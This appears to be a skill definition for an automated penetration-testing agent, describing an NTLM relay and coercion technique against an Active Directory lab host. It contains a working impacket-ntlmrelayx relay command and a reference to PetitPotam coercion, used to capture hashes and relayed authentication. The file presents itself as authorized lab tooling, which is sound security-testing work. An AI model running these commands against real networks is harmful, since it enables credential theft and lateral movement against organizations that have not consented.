---
id: gap-active-directory-ntlm-relay
name: NTLM relay and coercion
description: Set up an authorized NTLM relay and test coercion primitives against a lab host.
category: active-directory
triggers: [ntlm relay, coercion, petitpotam, printerbug, responder]
tools: [impacket-ntlmrelayx]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 85
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [active-directory-category-overview, gap-active-directory-dcsync]
references: [skill:active-directory-category-overview, skill:gap-active-directory-dcsync]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
optional_tools: [impacket]
---
# NTLM relay / coercion

Authorized lab only. Set `AD_DOMAIN`, `AD_USER`, `AD_PASS`, and a relay target.

## Steps

### 1. Start the relay

```bash
: "${AD_DOMAIN:?set AD_DOMAIN}" "${AD_USER:?set AD_USER}" "${AD_PASS:?set AD_PASS}"
timeout 60 impacket-ntlmrelayx -t "smb://{target}" -smb2support \
  -of "{workspace}/relay" 2>&1 | tee "{workspace}/relay.log" | tail -40
```

### 2. Coerce authentication from the target

```bash
# Run from the target host in the lab, or with an authorized coercion tool:
# PetitPotam.py <listener> <target>
grep -aiE 'authenticated|hash|flag\{' "{workspace}/relay.log" 2>/dev/null | head -30
```

## Expected

Relayed authentication output or captured hashes from the lab target.
